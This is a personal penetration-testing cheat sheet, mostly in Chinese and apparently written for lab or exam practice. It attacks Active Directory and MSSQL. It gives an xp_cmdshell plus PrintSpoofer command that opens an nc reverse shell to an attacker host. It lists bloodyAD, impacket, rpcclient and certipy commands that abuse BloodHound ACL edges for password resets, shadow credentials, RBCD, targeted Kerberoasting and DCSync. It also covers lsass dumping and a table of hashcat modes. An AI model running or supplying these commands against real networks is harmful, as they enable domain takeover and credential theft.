执行， 注意cmd 是当前shell的路径， nc和PrintSpoofer 都用绝对路径运行（这个shell cd 出不去的，所以都用绝对路径）
```
EXEC xp_cmdshell 'C:\Users\Public\PrintSpoofer.exe -c "C:\Windows\System32\cmd.exe /c C:\Users\Public\nc.exe KALI_IP 443 -e cmd.exe"';
```
```

 
 #正常作业命令
 
SELECT SYSTEM_USER;
SELECT IS_SRVROLEMEMBER('sysadmin');
SELECT name FROM sys.databases;

-- 查看当前数据库中的表
SELECT TABLE_SCHEMA, TABLE_NAME
FROM INFORMATION_SCHEMA.TABLES
WHERE TABLE_TYPE = 'BASE TABLE';
 
 00! Bloodhound relation PE
 
 	-ForceChangePassword
rpcclient -U '$DOMAIN/$USER%PASS' $IP -c 'setuserinfo2 $TUSER 23 "NewPass123!"'
bloodyad -d $DOMAIN -u $USER -p $PASS --host $IP set password $TUSER 'NewPass123!'
nxc smb "$IP" -u "$USER" -p "$PASS" -M change-password -o USER="$TUSER" NEWPASS=NewPass123!
net rpc password "$TUSER" "newP@ssword2022" -U "$DOMAIN"/"$USER"%"$PASS" -S "$DOMAIN"

02! AllExtendedRights | 包含ForceChangePassword，可重置用户密码
bloodyad -d $DOMAIN -u $USER -p $PASS --host $IP set password $TUSER 'NewPass@123'

03! GenericAll (User) | 完全控制用户：重置密码 / Shadow Creds
bloodyad -d $DOMAIN -u $USER -p $PASS --host $IP add keyCredentialLink $TUSER

04! GenericAll (Group) | 完全控制组：添加成员
bloodyad -d $DOMAIN -u $USER -p $PASS --host $IP add groupMember $TGROUP $USER

05! GenericAll (Computer) | 完全控制计算机：配置RBCD
bloodyad -d $DOMAIN -u $USER -p $PASS --host $IP add rbcd $TCOMP $USER

06! AddMember | 向组内添加任意账号
bloodyad -d $DOMAIN -u $USER -p $PASS --host $IP add groupMember $TGROUP $TUSER

07! AddSelf | 将自己加入目标组
bloodyad -d $DOMAIN -u $USER -p $PASS --host $IP add groupMember $TGROUP $USER

08! GenericWrite (User) | 写入SPN，定向Kerberoast   # 成功过 两个命令一起
bloodyad -d $DOMAIN -u $USER -p $PASS --host $IP set object $TUSER servicePrincipalName -v 'fake/spn.$DOMAIN'     ###  这个命令之后，下面就可以随便用一个domian user kerbroasting， 就正常的kerbroasting  注意 这里要用单引号去圈住 domain 而不是 双引号

impacket-GetUserSPNs $DOMAIN/$USER:"$PASS" -dc-ip $IP -request -outputfile kerb.txt


impacket-GetUserSPNs orion.local/b.williams:'williams123' -dc-ip 10.0.0.5 -request -outputfile kerb.txt

这是另一种方法 （高效）
certipy-ad shadow auto -u 's.mitchell@orion.local' -p 'NewPass123!' -account 'm.white' -dc-ip 10.0.0.5
certipy-ad shadow auto -u "$USER@$DOMAIN" -p $PASS -account "$TUSER" -dc-ip $IP


09! WriteDacl | 修改ACL，给自己授予GenericAll / DCSync权限
impacket-dacledit.py $DOMAIN/$USER:'$PASS' -action write -rights GenericAll -principal $USER -target $TUSER
impacket-dacledit.py $DOMAIN/$USER:'$PASS' -action write -rights DCSync -principal $USER -target $DOMAIN


00! Dump!

pypykatz lsa minidump lsass.DMP


GeneralAll!

```
# Group GenericAll
bloodyAD -d domain.local -u user -p 'pass' add groupMember "Domain Admins" user

# User GenericAll - reset pass

bloodyAD -d domain.local -u user -p 'pass' add shadowCredential target

net rpc password "TargetUser" "newP@ssword2022" -U "DOMAIN"/"ControlledUser"%"Password" -S "DomainController"
net rpc password "$NUSER" "newP@ssword2022"  -U "$DOMAIN"/"$USER"%"PASS" -S "$IP"


# Computer GenericAll - RBCD
addcomputer.py domain.local/user -dc-ip <IP> -hashes :<hash> -computer-name FAKE01 -computer-pass 'P@ssw0rd'
rbcd.py -dc-ip <IP> -t DC01 -f FAKE01 domain\\user -hashes :<hash>
impacket-getST -spn cifs/DC01.domain.local domain/FAKE01\$:'P@ssw0rd' -impersonate Administrator -dc-ip <IP>
export KRB5CCNAME=Administrator.ccache
impacket-psexec -k -no-pass DC01.domain.local
bloodyAD -d domain.local -u user -p 'pass' add shadowCredential DC01$

# Domain GenericAll - DCSync
bloodyAD -d domain.local -u user -p 'pass' add dcsync user
impacket-secretsdump -just-dc domain.local/user:'pass'@dc01
```


CUT！！

分割空格

cut -d $'\t' -f2 users.txt
cut -d $'\t' -f2-4 users.txt 
awk -F '\t' '{print $2,$5}' users.txt          # 或者   awk '{print $2,$5}' users.txt

其他符号
cut -d ',' -f2
awk -F ',' '{print $2}'

 4. 冒号 `:`

`/etc/passwd`、很多 creds 格式 `user:pass`。

```
cut -d ':' -f2
awk -F ':' '{print $2}'
```


- `0` raw MD5
- `100` raw SHA‑1
- `1400` raw SHA‑256
- `500` md5crypt (old Linux)
- `7400` sha256crypt
- `1800` sha512crypt (modern Linux shadow)
- `1000` NTLM
- `3000` LM
- `5500` NetNTLMv1
- `5600` NetNTLMv2
- `13100` Kerberoast (TGS‑REP etype 23)
- `18200` AS‑REP roast (AS‑REP etype 23)
- `13400` KeePass 2
- `1600` Apache apr1 MD5
- `3200` bcrypt

破解不了的时候 -r /usr/share/john/rules/best64.rule --force
